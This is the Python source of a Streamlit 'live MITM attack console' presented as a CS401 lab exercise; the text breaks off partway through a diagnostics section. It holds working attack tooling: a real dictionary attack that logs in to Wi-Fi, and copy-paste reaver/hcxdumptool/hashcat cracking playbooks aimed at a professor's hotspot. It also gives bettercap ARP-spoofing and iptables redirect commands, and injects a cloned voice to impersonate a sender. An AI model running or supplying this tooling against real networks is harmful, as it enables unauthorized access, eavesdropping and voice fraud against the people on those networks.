#!/usr/bin/env python3
"""
live/gui_mitm.py  —  LIVE MITM attack console (phased, like the file-based one).

Same guided flow as the non-live dashboard, but it drives the *live streaming*
engine instead of discrete captured messages:

  ⓪ Network access   — scan WiFi, (demo) brute-force the password, log in.
  ① Get in the middle — scan the LAN, pick the sender & receiver, spoof them.
  ② Decrypt the channel — hear the stream go from NOISE → clear with the stolen key.
  ③ Clone the voice   — load / generate a pre-made clone of the sender.
  ④ Active / passive  — relay the real voice (passive) or inject the clone (active).

Authorized lab use only, on an owned/isolated network with a consenting
participant. Lesson: encryption gives confidentiality, not authenticity.

Run:  ./run.sh mitm        (or: uv run streamlit run gui_mitm.py)
"""
import html
import os
import hashlib
import re
import socket
import subprocess
import sys
import time

_HERE = os.path.dirname(os.path.abspath(__file__))
_ROOT = os.path.dirname(_HERE)
_MITM = os.path.join(_ROOT, "MITM")
for _p in (_HERE, _ROOT, _MITM):
    if _p not in sys.path:
        sys.path.insert(0, _p)

import streamlit as st

import crypto_core                                   # noqa: E402
import stream_proto as sp                            # noqa: E402
import wifi_crack                                    # noqa: E402  (real auto nmcli attack)
from live_engine import MitmEngine, SD_OK, SD_ERR    # noqa: E402
from gui_common import inject_css, level_bar, pill   # noqa: E402

# --- live wire defaults -----------------------------------------------------
LISTEN_PORT = sp.__dict__.get("LIVE_PORT", 12348)    # sender → us (and → receiver)
WORDLIST_PATH = next((p for p in (os.path.join(_ROOT, "wordlist.txt"),
                                  os.path.join(_HERE, "wordlist.txt"))
                      if os.path.exists(p)), os.path.join(_ROOT, "wordlist.txt"))
CLONE_PATH = os.path.join(_HERE, "_clone.wav")
EXAMPLE_WAV = os.path.join(_ROOT, "samples", "example_voice.wav")   # built-in clone sample


# ---------------------------------------------------------------------------
# terminal-style helpers (match the look of the file-based console)
# ---------------------------------------------------------------------------
def inject_term_css():
    st.markdown("""
      <style>
      .term {background:#0b0f14; color:#39ff14; font-family:'DejaVu Sans Mono',
             'Courier New',monospace; padding:12px 14px; border-radius:8px;
             font-size:12.5px; line-height:1.45; white-space:pre-wrap;
             border:1px solid #1f2a36; max-height:360px; overflow:auto;}
      .term.run {border-color:#39ff14; box-shadow:0 0 8px rgba(57,255,20,.25);}
      .term .cursor {animation:blink 1s step-end infinite;}
      @keyframes blink {50%{opacity:0;}}
      .termbar {font-family:monospace; font-size:11px; color:#9fb3c8;
                background:#121821; padding:4px 10px; border-radius:6px 6px 0 0;
                border:1px solid #1f2a36; border-bottom:none;}
      .dot {height:9px;width:9px;border-radius:50%;display:inline-block;margin-right:5px;}
      .green {background:#39ff14;} .grey {background:#6b7785;}
      </style>""", unsafe_allow_html=True)


def term_block(title, text, running=False):
    dot = "green" if running else "grey"
    state = "● running" if running else "done"
    cur = "<span class='cursor'>▌</span>" if running else ""
    st.markdown(
        f"<div class='termbar'><span class='dot {dot}'></span>{html.escape(title)} "
        f"&nbsp;—&nbsp;{state}</div>"
        f"<div class='term {'run' if running else ''}'>{html.escape(text)}{cur}</div>",
        unsafe_allow_html=True)


def fmt(sec):
    return time.strftime("%H:%M:%S", time.gmtime(sec))


# ---------------------------------------------------------------------------
# network discovery helpers (same approach as the file-based console)
# ---------------------------------------------------------------------------
def detect_my_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80)); ip = s.getsockname()[0]; s.close()
        return ip
    except Exception:
        return "127.0.0.1"


def detect_iface():
    try:
        out = subprocess.run(["ip", "route"], capture_output=True, text=True, timeout=5).stdout
        for line in out.splitlines():
            if line.startswith("default") and " dev " in line:
                return line.split(" dev ")[1].split()[0]
    except Exception:
        pass
    return "wlo1"


def scan_networks():
    try:
        out = subprocess.run(["nmcli", "-t", "-f", "SSID,BSSID,CHAN,SIGNAL,SECURITY",
                              "dev", "wifi", "list", "--rescan", "auto"],
                             capture_output=True, text=True, timeout=25).stdout
    except Exception as exc:
        st.session_state["scan_error"] = str(exc); return []
    nets, seen = [], set()
    for line in out.splitlines():
        if not line.strip():
            continue
        parts = [p.replace("\\:", ":") for p in re.split(r"(?<!\\):", line)]
        if len(parts) < 5:
            continue
        s, b, ch, sig, sec = parts[:5]
        if (s, b) in seen:
            continue
        seen.add((s, b))
        nets.append({"ssid": s or "<hidden>", "bssid": b, "chan": ch,
                     "signal": sig, "security": sec})
    return nets


def scan_lan(timeout=3):
    """Ping-sweep this machine's /24 and read the ARP table to find other devices."""
    my = detect_my_ip()
    if my == "127.0.0.1" or my.count(".") != 3:
        return []
    base = ".".join(my.split(".")[:3])
    procs = []
    for i in range(1, 255):
        ip = f"{base}.{i}"
        if ip == my:
            continue
        procs.append(subprocess.Popen(["ping", "-c", "1", "-W", "1", ip],
                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL))
    t0 = time.time()
    for p in procs:
        try:
            p.wait(timeout=max(0.05, timeout - (time.time() - t0)))
        except Exception:
            try:
                p.kill()
            except Exception:
                pass
    entries = []
    try:
        out = subprocess.run(["ip", "neigh", "show"], capture_output=True, text=True, timeout=5).stdout
        for line in out.splitlines():
            parts = line.split()
            if len(parts) >= 5 and parts[0].startswith(base + ".") and "lladdr" in parts:
                entries.append({"ip": parts[0], "mac": parts[parts.index("lladdr") + 1]})
    except Exception:
        pass
    entries.append({"ip": my, "mac": "(this attacker machine)"})
    return sorted({e["ip"]: e for e in entries}.values(),
                  key=lambda e: tuple(int(x) for x in e["ip"].split(".")))


def ip_forward_state():
    try:
        with open("/proc/sys/net/ipv4/ip_forward") as f:
            return f.read().strip()
    except Exception:
        return "?"


def redirect_rules():
    """Best-effort: list nat PREROUTING REDIRECT rules. Reading iptables needs root,
    so try passwordless sudo first; returns (rules, could_read)."""
    for cmd in (["sudo", "-n", "iptables", "-t", "nat", "-S", "PREROUTING"],
                ["iptables", "-t", "nat", "-S", "PREROUTING"]):
        try:
            p = subprocess.run(cmd, capture_output=True, text=True, timeout=5)
            if p.returncode == 0:
                return [ln for ln in p.stdout.splitlines() if "REDIRECT" in ln], True
        except Exception:
            continue
    return [], False


def load_wordlist():
    """Passwords in EXACT file order — line N is the Nth password the attack tries.
    No reordering, no auto-appended entries: what you put on line 5 is attempt #5."""
    try:
        with open(WORDLIST_PATH, encoding="utf-8", errors="replace") as f:
            return [ln.strip() for ln in f if ln.strip()]
    except FileNotFoundError:
        return ["123456", "password", "12345678", "qwerty"]


# ---------------------------------------------------------------------------
# the live engine (one shared background instance)
# ---------------------------------------------------------------------------
@st.cache_resource
def get_engine():
    """One shared MITM engine for the whole session (never keyed on the mutable
    target/port, so changing the receiver never spawns a second port-holder)."""
    return MitmEngine("127.0.0.1", LISTEN_PORT, LISTEN_PORT)


# ---------------------------------------------------------------------------
# page
# ---------------------------------------------------------------------------
st.set_page_config(page_title="Live MITM Console (CS401)", page_icon="🎧", layout="wide")
inject_css()
inject_term_css()
st.title("🎧 Live MITM Attack Console — CS401")
st.caption("Authorized lab demonstration on an owned, isolated network with a "
           "consenting participant. The voice is streamed LIVE — encrypted frames "
           "play as noise until the channel is decrypted. Lesson: encryption ≠ authenticity.")

if not SD_OK:
    st.error(f"Audio engine unavailable: {SD_ERR}\n\nInstall: `pip install sounddevice` "
             "(Linux also `sudo apt install -y libportaudio2`). You can still prepare "
             "phases ⓪/① here, but live audio needs a working sound device.")

# chosen targets / ports (filled by Phase ①, with sane defaults)
receiver_ip = st.session_state.get("recv_ip", "127.0.0.1")
listen_port = int(st.session_state.get("listen_port", LISTEN_PORT))
recv_port = int(st.session_state.get("recv_port", LISTEN_PORT))
eng = get_engine()
eng.receiver_ip = receiver_ip        # push current targets onto the shared engine
eng.receiver_port = recv_port
if not eng.running:                  # listen port only applies at bind time
    eng.listen = listen_port

# progress strip
done = lambda b: "✅" if b else "⬜"
s0 = bool(st.session_state.get("cracked_pw"))
s1 = bool(st.session_state.get("recv_ip"))
s2 = bool(eng.stolen_key)
s3 = eng._clone_frames is not None
s4 = bool(eng.active)
st.markdown(
    f"**Progress:**  {done(s0)} ⓪ Access  &nbsp; {done(s1)} ① In the middle  &nbsp; "
    f"{done(s2)} ② Decrypt  &nbsp; {done(s3)} ③ Clone  &nbsp; {done(s4)} ④ Attack"
    f"  &nbsp;&nbsp;|&nbsp;&nbsp; engine: **{eng.state}**"
    + (f" · stolen key `{eng.stolen_key[:16]}…`" if eng.stolen_key else ""))

tab0, tab1, tab2, tab3, tab4, tab5 = st.tabs(
    ["⓪ Network access", "① Get in the middle", "② Decrypt the channel",
     "③ Clone the voice", "④ Active / passive attack", "⑤ Tests"])

# ---------------------------------------------------------------------------
# PHASE 0 — ACCESS
# ---------------------------------------------------------------------------
with tab0:
    st.subheader("Phase 0 — break into the Wi-Fi network")

    st.markdown("### A. Scan for networks")
    if st.button("📡 Scan now", key="wifi_scan"):
        st.session_state["nets"] = scan_networks()
    nets = st.session_state.get("nets", [])
    if st.session_state.get("scan_error"):
        st.error(st.session_state["scan_error"])
    ssid = ""
    if nets:
        st.dataframe([{"SSID": n["ssid"], "Signal": n["signal"], "Chan": n["chan"],
                       "Security": n["security"], "BSSID": n["bssid"]} for n in nets],
                     use_container_width=True, hide_index=True)
        labels = [f'{n["ssid"]} (signal {n["signal"]}, {n["security"]})' for n in nets]
        ssid = nets[st.selectbox("Pick the target network", range(len(nets)),
                                 format_func=lambda i: labels[i], key="wifi_pick")]["ssid"]
    else:
        st.caption("Click Scan to list the Wi-Fi networks around you, then pick your target.")

    st.markdown("### B. Try the password list (in order, until it connects)")
    words = load_wordlist()
    st.caption(f"Loaded **{len(words)}** passwords from `{WORDLIST_PATH}`, tried **top to "
               f"bottom** — line N is the Nth attempt. **Open that file in any text editor "
               f"and add your own guesses** (put your best guess for the professor on line 1 "
               f"so it's tried first). Save, then click below.")

    mode = st.radio("Attack mode", [
        "🔴 Real — actually connect to the selected network with each password (nmcli)",
        "🟡 Simulated — just animate on screen (no real connection)"],
        key="wifi_mode",
        help="Real mode is a genuine online dictionary attack: it dials the AP with every "
             "password in order and stops the instant one works. Simulated mode only plays "
             "the animation (use it with no AP around, or to rehearse).")
    real = mode.startswith("🔴")

    cset = st.columns([2, 2])
    n_try = cset[0].number_input("How many to try (from line 1)", min_value=1,
                                 max_value=len(words), value=len(words), step=10,
                                 key="wifi_ntry",
                                 help="Defaults to the WHOLE list. Each real attempt takes a "
                                      "few seconds, so put likely guesses near the top. It "
                                      "runs right here and stops the moment one connects.")
    skip_short = cset[1].checkbox("Skip passwords under 8 chars (invalid Wi-Fi keys)",
                                  value=real, key="wifi_skipshort",
                                  help="WPA2 keys must be ≥8 characters, so shorter famous "
                                       "passwords can never work — skipping them saves time.")
    known = ""
    if not real:
        known = st.text_input("(Simulated) which password is the right one?", value="",
                              key="wifi_known",
                              help="For the animation to 'find' one, type the AP's real "
                                   "password; leave blank to just run through the list.")

    if st.button("🚀 Start the attack — try every password automatically",
                 type="primary", disabled=not ssid, key="wifi_bf"):
        subset = words[:int(n_try)]
        ph = st.empty(); start = time.time(); recent = []; found = None; tried = 0
        for i, pw in enumerate(subset, 1):
            if skip_short and len(pw) < 8:
                recent.append(f"  –  line {i:>3}: {pw}  (skipped, <8 chars)"); recent = recent[-12:]
                with ph.container():
                    term_block(f"dictionary attack on {ssid}",
                               f"      skipping short key on line {i}…\n\n"
                               + "\n".join(recent), running=True)
                continue
            tried += 1
            if real:
                ok, msg = wifi_crack.try_password(ssid, pw)   # cleans stale profile each try
            else:
                ok, msg = (known.strip() != "" and pw == known.strip()), "simulated"
                time.sleep(0.15)
            elapsed = time.time() - start
            recent.append(f"  {'✓' if ok else '✗'}  line {i:>3}: {pw}"); recent = recent[-12:]
            lines = [f"      target SSID : {ssid}",
                     f"      mode        : {'REAL (nmcli connect)' if real else 'SIMULATED'}",
                     f"      [{fmt(elapsed)}] attempt {i}/{len(subset)} "
                     f"({tried} actually dialed)", "",
                     f"      trying  ->  {pw}", "", "      recent:", *recent]
            if ok:
                lines += ["", f"      ✅ CONNECTED with: {pw}"]
            with ph.container():
                term_block(f"dictionary attack on {ssid}", "\n".join(lines), running=not ok)
            if ok:
                found = pw; break
        if found:
            st.session_state["cracked_pw"] = found
            st.session_state["cracked_ssid"] = ssid
            st.session_state["login_ok"] = real          # only 'real' mode truly joined
        else:
            st.session_state.pop("cracked_pw", None)
            st.warning(f"None of the first {len(subset)} passwords worked. Add better guesses "
                       f"to the top of `{WORDLIST_PATH}`, raise the count, or — if the password "
                       f"is long & random — it isn't dictionary-crackable (the defensive lesson).")

    if st.session_state.get("cracked_pw"):
        pw = st.session_state["cracked_pw"]
        st.success(f"🔑 PASSWORD FOUND: **{pw}**")
        if st.session_state.get("login_ok"):
            st.success(f"🌐 Really connected — attacker is now ON "
                       f"“{st.session_state.get('cracked_ssid', ssid)}”. Go to Phase ①.")
        else:
            st.info(f"(Simulated hit.) To really join: "
                    f"`nmcli dev wifi connect \"{st.session_state.get('cracked_ssid', ssid)}\" "
                    f"password \"{pw}\"`, then go to Phase ①.")

    st.markdown("### C. The REAL attack (for the professor's hotspot)")
    st.caption("The animation above is a simulation. On the day, run these against the "
               "AP you are authorised to attack. Full detail: `WIFI_ATTACK_GUIDE.md`.")
    iface0 = st.session_state.get("iface", detect_iface())
    with st.expander("⏱️ 15-minute break-in playbook (copy-paste)"):
        st.code(
            "# prepare BEFORE the clock starts\n"
            "sudo apt install -y aircrack-ng hcxtools hcxdumptool reaver hashcat\n"
            "gunzip -k /usr/share/wordlists/rockyou.txt.gz 2>/dev/null\n"
            "printf '%s\\n' CS401 cs401 msa2024 MSA2024 Cairo2024 egypt2024 \\\n"
            "  password123 12345678 11111111 eyadmg8910 $(date +%Y) > targeted.txt\n\n"
            f"# Track A — WPS (routers; password-independent, SECONDS if vulnerable)\n"
            f"sudo airmon-ng check kill && sudo airmon-ng start {iface0}\n"
            f"sudo wash -i {iface0}\n"
            f"sudo reaver -i {iface0} -b <AP_BSSID> -c <CH> -K 1 -vv\n\n"
            f"# Track B — PMKID + GPU crack (no client needed)\n"
            f"sudo hcxdumptool -i {iface0} -o d.pcapng --enable_status=1   # ~1-2 min, Ctrl+C\n"
            "hcxpcapngtool -o h.22000 d.pcapng\n"
            "hashcat -m 22000 h.22000 targeted.txt                         # guesses first\n"
            "hashcat -m 22000 h.22000 rockyou.txt -r /usr/share/hashcat/rules/best64.rule\n\n"
            f"# restore afterwards\n"
            f"sudo airmon-ng stop {iface0} && sudo systemctl restart NetworkManager",
            language="bash")
        st.markdown("- **Router with WPS →** Pixie-Dust (`reaver -K`): fastest, any password.\n"
                    "- **Otherwise →** PMKID + `hashcat rockyou + best64`, **targeted.txt tried first**.\n"
                    "- Grow `targeted.txt` with anything you know about the professor (name, "
                    "course `CS401`, room, year).")

# ---------------------------------------------------------------------------
# PHASE 1 — GET IN THE MIDDLE (spoofing)
# ---------------------------------------------------------------------------
with tab1:
    st.subheader("Phase 1 — get between the sender and the receiver")
    my_ip = detect_my_ip()

    method = st.radio(
        "Interception method",
        ["🎯 Direct (reliable — works on any Wi-Fi, no ARP needed)",
         "🕵️ ARP spoofing (stealthy — needs a Wi-Fi without client isolation)"],
        key="live_method",
        help="ARP spoofing silently redirects traffic, but many routers / all phone "
             "hotspots block client-to-client traffic. Direct mode always works: the "
             "sender simply points at this attacker.")

    st.markdown("### A. Discover the two victims (scan the LAN)")
    iface = st.text_input("Your Wi-Fi interface", value=st.session_state.get("iface", detect_iface()),
                          key="live_iface")
    st.session_state["iface"] = iface
    if st.button("🔎 Scan the network for devices", key="live_lanscan"):
        with st.spinner("ping-sweeping the subnet…"):
            st.session_state["lan"] = scan_lan()
    lan = st.session_state.get("lan", [])
    sender_ip = chosen_recv = ""
    if lan:
        st.dataframe([{"IP": e["ip"], "MAC": e["mac"]} for e in lan],
                     use_container_width=True, hide_index=True)
        ips = [e["ip"] for e in lan]
        c = st.columns(2)
        sender_ip = c[0].selectbox("Which device is the SENDER?", ips, key="live_pick_sender")
        chosen_recv = c[1].selectbox("Which device is the RECEIVER?", ips,
                                     index=min(1, len(ips) - 1), key="live_pick_recv")
        st.session_state["sender_ip"] = sender_ip
        st.session_state["recv_ip"] = chosen_recv
    else:
        st.caption("Click Scan (after all three laptops are on the Wi-Fi and have pinged "
                   "each other once) to list devices and pick the sender & receiver.")

    sip = sender_ip or "<sender-ip>"
    rip = chosen_recv or st.session_state.get("recv_ip", "<receiver-ip>")

    st.markdown("### B. Ports")
    colp = st.columns(2)
    lp = colp[0].number_input("Listen port (sender → us)", min_value=1024, max_value=65535,
                              value=listen_port, step=1, key="live_lp")
    rp = colp[1].number_input("Receiver port (us → receiver)", min_value=1024, max_value=65535,
                              value=recv_port, step=1, key="live_rp")
    st.session_state["listen_port"] = int(lp)
    st.session_state["recv_port"] = int(rp)

    # ---- attack mode is chosen HERE (moved out of Phase ④) -----------------
    st.markdown("### 🎚️ Attack mode — decide now what you'll do in the middle")
    amode = st.radio(
        "Mode",
        ["🟢 Passive — listen only (the receiver still hears the REAL sender)",
         "😈 Active — CUT the channel and speak to the receiver in the sender's voice"],
        index=1 if st.session_state.get("attack_mode") == "active" else 0,
        key="phase1_attack_mode", label_visibility="collapsed")
    active_mode = amode.startswith("😈")
    st.session_state["attack_mode"] = "active" if active_mode else "passive"

    if active_mode:
        st.markdown("**Load the voice to broadcast as the sender** (this is the WAV that gets "
                    "streamed to the receiver once you start — the real sender is cut off):")
        colx = st.columns([3, 2])
        up1 = colx[0].file_uploader("Upload a WAV to speak as the sender", type=["wav"],
                                    key="p1_clone_up", label_visibility="collapsed")
        if colx[1].button("🎙️ Use the example voice", key="p1_example",
                          use_container_width=True):
            try:
                n = eng.load_clone(EXAMPLE_WAV)
                st.session_state["clone_ready"] = True
                st.success(f"Example voice loaded — {n} frames (`samples/example_voice.wav`).")
            except Exception as exc:  # noqa: BLE001
                st.error(f"Could not load the example: {exc}")
        if up1 is not None:
            with open(CLONE_PATH, "wb") as f:
                f.write(up1.getvalue())
            try:
                n = eng.load_clone(CLONE_PATH)
                st.session_state["clone_ready"] = True
                st.success(f"Loaded {n} frames to broadcast.")
                st.audio(up1.getvalue(), format="audio/wav")
            except Exception as exc:  # noqa: BLE001
                st.error(f"Could not load WAV: {exc}")
        st.caption("Want the attacker's *own words* in the sender's voice? Make it in "
                   "**③ Clone** (type text → cloned speech, or record → voice-convert) — it "
                   "loads here automatically, then stream it live.")
        if eng._clone_frames is None:
            st.warning("⚠️ No voice loaded yet — upload a WAV or click *Use the example voice* "
                       "before you start, or the receiver will just hear the cut (silence).")
        else:
            st.success(f"🎭 Ready — {len(eng._clone_frames)} frames will be streamed to the "
                       f"receiver as the sender. The real voice is suppressed.")
    else:
        st.caption("Passive: you relay the real voice untouched and eavesdrop in **② Decrypt** "
                   "(ciphertext noise → clear speech with the stolen key).")

    # push the Phase-① decision onto the engine (active cuts the channel; the clone
    # streams once one is loaded)
    eng.active = active_mode
    st.divider()

    if method.startswith("🎯"):
        st.success(f"**Direct intercept — this attacker is at `{my_ip}`.**")
        st.markdown(
            f"1. On the **sender**: set **Receiver IP = `{my_ip}`** (this attacker) and "
            f"**port = {int(lp)}**, then start speaking.\n"
            f"2. On the **MITM (here)**: pick the real **receiver** above so we forward to it "
            f"(`{rip}:{int(rp)}`), then go to **② Decrypt** and press **Start intercepting**.\n\n"
            f"No ARP, no `iptables`, no `sudo` — the attacker is literally in the path. "
            f"Use this if ARP spoofing captured nothing.")
    else:
        st.markdown(
            "ARP spoofing lies to both victims — *“I am the receiver”* to the sender and "
            "vice-versa — so their packets detour through this laptop, where `iptables` "
            "redirects them into our live listener.")
        st.warning("⏱️ **ORDER MATTERS.** `REDIRECT` only diverts a connection **when it "
                   "opens**. If the sender is already streaming when you add the rule, that "
                   "connection keeps being *forwarded* straight to the receiver and never "
                   "reaches this app (you'll see the receiver ACKing the sender directly in "
                   "tcpdump). So: set up §C **first**, then open a **fresh** sender "
                   "connection — **⏹ Stop then ▶ Start on the sender** — after the rule is live.")
        st.markdown("### C. Position yourself — run these on the MITM laptop (as root)")
        st.success(f"**One-command option (terminal):** does all of §C + bettercap and "
                   f"auto-restores on Ctrl+C —\n\n"
                   f"```bash\ncd live\nsudo ./spoof.sh {iface} {sip} {rip} {int(rp)}\n```\n"
                   f"Then run the MITM app: `./run.sh mitm` (GUI) or "
                   f"`python3 live_mitm.py --receiver {rip}` (terminal).")
        st.caption("…or run the individual commands below if you prefer:")
        st.code(f"sudo sysctl -w net.ipv4.ip_forward=1\n"
                f"sudo iptables -I FORWARD -i {iface} -o {iface} -j ACCEPT\n"
                f"# divert the voice stream into THIS app (no -s: matches the sender"
                f" whatever its IP):\n"
                f"sudo iptables -t nat -A PREROUTING -i {iface} "
                f"-p tcp --dport {int(rp)} -j REDIRECT --to-port {int(lp)}\n"
                f"# clear any flow that opened BEFORE the rule, so it re-hits the rule:\n"
                f"sudo apt install -y conntrack 2>/dev/null; sudo conntrack -F\n"
                f"# start the spoof (keep this window open):\n"
                f"sudo bettercap -iface {iface} -eval "
                f"\"set arp.spoof.internal true; set arp.spoof.targets {sip},{rip}; "
                f"set arp.spoof.fullduplex true; arp.spoof on\"",
                language="bash")
        st.markdown(
            f"- **`iptables -t nat -A PREROUTING … REDIRECT --to-port {int(lp)}`** — diverts "
            f"the sender's connection up into this program instead of letting the kernel "
            f"forward it on. Only applies to connections that **open after** it exists.\n"
            f"- **`conntrack -F`** — wipes the tracked state of any stream that was already "
            f"open, forcing it to be re-evaluated (so you don't have to reboot the sender's "
            f"Wi-Fi). Pair it with a **Stop→Start on the sender** for a clean new connection.\n"
            f"- **`-I FORWARD -i {iface} -o {iface} -j ACCEPT`** — if **Docker** is installed "
            f"it sets FORWARD to **DROP**, black-holing the victims (their Wi-Fi drops).\n"
            f"- **`arp.spoof.internal true`** — poisons traffic **between the two LAN "
            f"devices**, not just the gateway; without it the voice stream never reaches you.")
        st.caption("On the sender set **Receiver IP = the receiver's REAL IP** "
                   f"(`{rip}`), not this attacker — ARP spoofing does the redirect invisibly.")

        st.markdown("### D. ✅ Verify — read your `tcpdump` correctly")
        st.code(f"sudo tcpdump -i {iface} -n tcp port {int(rp)}", language="bash")
        st.markdown(
            f"- **No packets at all** → ARP spoof isn't diverting traffic (Wi-Fi client "
            f"isolation / phone hotspot). Switch Phase ① to **🎯 Direct**.\n"
            f"- **Packets from the sender, AND the receiver `{rip}.{int(rp)} > sender` ACKing "
            f"them** → the connection is going **end-to-end** (not intercepted). It opened "
            f"before the rule — run `conntrack -F` and **Stop→Start the sender**.\n"
            f"- **Packets from the sender but the receiver is NOT ACKing** → REDIRECT grabbed "
            f"it; this app is now the endpoint. Check Phase ② for the stolen key. Confirm hits:\n"
            f"  ```\n  sudo iptables -t nat -L PREROUTING -n -v   # REDIRECT line pkts > 0\n  ```")

        st.markdown("#### 🧹 Stop the attack & restore the network (run when done)")
        st.code(f"# Ctrl+C the bettercap window first, then:\n"
                f"sudo iptables -D FORWARD -i {iface} -o {iface} -j ACCEPT\n"
                f"sudo iptables -t nat -D PREROUTING -i {iface} "
                f"-p tcp --dport {int(rp)} -j REDIRECT --to-port {int(lp)}\n"
                f"sudo sysctl -w net.ipv4.ip_forward=0\n"
                f"sudo systemctl restart NetworkManager",
                language="bash")

    if not st.session_state.get("recv_ip"):
        st.warning("⚠️ Pick the **RECEIVER** above before you start intercepting, so we know "
                   "where to relay the real voice. Until then we would have nowhere to forward.")

# ---------------------------------------------------------------------------
# PHASE 2 — DECRYPT THE CHANNEL (live: noise → clear)
# ---------------------------------------------------------------------------
with tab2:
    st.subheader("Phase 2 — decrypt the live channel (passive eavesdrop)")
    st.markdown(
        "Start intercepting, then flip **Eavesdrop**. With the stolen key OFF you hear the "
        "raw ciphertext as **noise**; with it ON the same stream becomes **clear speech** — "
        "live, as the sender talks. The key was handed to you in the clear in the handshake.")

    cc = st.columns(2)
    if cc[0].button("▶ Start intercepting", type="primary", use_container_width=True,
                    key="live_start", disabled=not SD_OK):
        eng.start()
    if cc[1].button("⏹ Stop", use_container_width=True, key="live_stop"):
        eng.stop()

    if st.button(("🔒 Eavesdrop: noise" if not eng.decrypt else "🔓 Eavesdrop: clear voice"),
                 use_container_width=True, key="live_eaves"):
        eng.decrypt = not eng.decrypt
        st.rerun()

    # --- ACTIVE: record your own voice and send it as the sender --------------
    if st.session_state.get("attack_mode") == "active":
        st.markdown("#### 😈 Active attack — send your voice to the receiver (as the sender)")
        st.caption("The real sender is cut off. Record below (or load a WAV) and it streams "
                   "live to the receiver, re-encrypted with the stolen key — so it looks genuine.")
        rec = st.audio_input("🎙️ Record a message, then it's sent automatically", key="live_rec")
        if rec is not None:
            data = rec.getvalue()
            h = hashlib.md5(data).hexdigest()
            if st.session_state.get("live_rec_hash") != h:   # only (re)load a NEW recording
                try:
                    with open(CLONE_PATH, "wb") as f:
                        f.write(data)
                    n = eng.load_clone(CLONE_PATH)
                    st.session_state["live_rec_hash"] = h
                    st.session_state["clone_ready"] = True
                    st.success(f"🎙️ Recorded — now broadcasting {n} frames to the receiver.")
                except Exception as exc:  # noqa: BLE001
                    st.error(f"Could not use the recording: {exc}")
            st.audio(data, format="audio/wav")
        colr = st.columns(2)
        if colr[0].button("🎙️ Use the example voice", key="live_use_example",
                          use_container_width=True):
            try:
                n = eng.load_clone(EXAMPLE_WAV)
                st.session_state["clone_ready"] = True
                st.success(f"Example voice loaded — broadcasting {n} frames.")
            except Exception as exc:  # noqa: BLE001
                st.error(f"Could not load example: {exc}")
        up2 = colr[1].file_uploader("…or upload a WAV", type=["wav"], key="live_up2",
                                    label_visibility="collapsed")
        if up2 is not None:
            try:
                with open(CLONE_PATH, "wb") as f:
                    f.write(up2.getvalue())
                n = eng.load_clone(CLONE_PATH)
                st.session_state["clone_ready"] = True
                st.success(f"Loaded {n} frames to broadcast.")
            except Exception as exc:  # noqa: BLE001
                st.error(f"Could not load WAV: {exc}")
        if eng._clone_frames is not None:
            st.success(f"🎭 Broadcasting {len(eng._clone_frames)} frames as the sender "
                       f"(the real voice is suppressed).")
        else:
            st.warning("No voice loaded yet — record or load one, or the receiver just hears "
                       "silence (the channel is cut).")
        if not eng.running:
            st.info("▶ This only takes effect once you press **Start intercepting** above "
                    "**and** the sender's stream actually reaches this app (watch for a "
                    "**sender IP + stolen key** in the status). No stream reaching us = "
                    "nothing to cut.")

    st.divider()

    @st.fragment(run_every=0.25)
    def decrypt_view():
        e = get_engine()
        if e.active:
            pill("🗣️ ACTIVE — broadcasting YOUR voice to the receiver", "#ff5a5a", "#ffffff")
        elif e.running and e.stolen_key:
            pill("🕵️ INTERCEPTING — live stream flowing through you", "#39ff14")
        elif e.running:
            pill(f"… {e.state}", "#ffcc33")
        else:
            pill("idle", "#6b7785", "#ffffff")
        st.write("")
        st.caption("What YOU hear: " + ("🔓 **clear voice** (decrypted with the stolen key)"
                                        if e.decrypt else "🔒 **noise** (raw ciphertext)"))
        level_bar(e.level if e.running else 0.0, "#39ff14" if e.decrypt else "#ff5a5a")
        if e.stolen_key:
            st.markdown(f"<div class='mono'>🔑 stolen key (from the clear handshake): "
                        f"{e.stolen_key}</div>", unsafe_allow_html=True)
        st.caption(f"State: **{e.state}**"
                   + (f" · sender `{e.sender_ip}` · {e.cipher_name}" if e.sender_ip else "")
                   + (f" · frames: {e.frames_seen}" if e.running else "")
                   + (f" · relay→ `{e.relay_target}` {'✅' if e.relay_ok else '…'}"
                      if e.relay_target else "")
                   + ("" if e.audio_ok else " · (no local speaker — intercept still works)")
                   + (f" · ⚠️ {e.error}" if e.error else ""))

    decrypt_view()

    st.markdown("**No stolen key / active won't cut?** Both mean the stream isn't reaching this "
                "app. First prove the app itself is fine, then it's purely a network issue:")
    if st.button("🧪 Prove interception + cut + inject work (loopback self-test)",
                 key="live_selftest"):
        with st.spinner("running a real sender→MITM→receiver test on THIS machine…"):
            cmd = ["uv", "run", "pytest", "-q", "tests/test_live_mitm.py"]
            try:
                p = subprocess.run(cmd, cwd=_ROOT, capture_output=True, text=True, timeout=150)
            except FileNotFoundError:
                p = subprocess.run([sys.executable, "-m", "pytest", "-q",
                                    "tests/test_live_mitm.py"],
                                   cwd=_ROOT, capture_output=True, text=True, timeout=150)
            st.session_state["selftest_out"] = (p.stdout or "") + (p.stderr or "")
            st.session_state["selftest_rc"] = p.returncode
    if "selftest_out" in st.session_state:
        if st.session_state["selftest_rc"] == 0:
            st.success("✅ On this machine the MITM **steals the key, relays in passive, and "
                       "CUTS + injects in active** — all pass. So if your live run catches "
                       "nothing or won't cut, the sender's stream is **not reaching this app**. "
                       "That's the network: use **🎯 Direct mode** (sender → THIS machine's IP), "
                       "or in ARP mode make sure REDIRECT is loaded + `conntrack -F` + the "
                       "sender opened a fresh connection. Watch the status above — until it "
                       "shows a **sender IP and a stolen key**, nothing is arriving to cut.")
        else:
            st.error(f"self-test FAILED (rc={st.session_state['selftest_rc']}) — this would be "
                     f"an app bug; paste the output below to me.")
        st.code("\n".join(st.session_state["selftest_out"].strip().splitlines()[-15:]),
                language="text")

    with st.expander("🩺 Diagnostics — “the MITM catches nothing”, read this"):
        st.markdown("The engine itself is tested end-to-end (`tests/test_live_mitm.py`), so "
                    "if nothing arrives the cause is almost always the **network path**. "
                    "Check these in order:")
        c = st.columns(2)
        with c[0]:
            st.markdown(f"**1. Is the listener up?**  \nengine state: `{eng.state}` on port "
                        f"`{eng.listen}` {'✅' if eng.running else '— press ▶ Start'}")
            ipf = ip_forward_state()
            st.markdown(f"**2. IP forwarding on?**  \n`net.ipv4.ip_forward = {ipf}` "
                        f"{'✅' if ipf == '1' else '❌ run the Phase ① §C commands'}")
        with c[1]:
            rules, could_read = redirect_rules()
            st.markdown("**3. REDIRECT rule present?**")
            if rules:
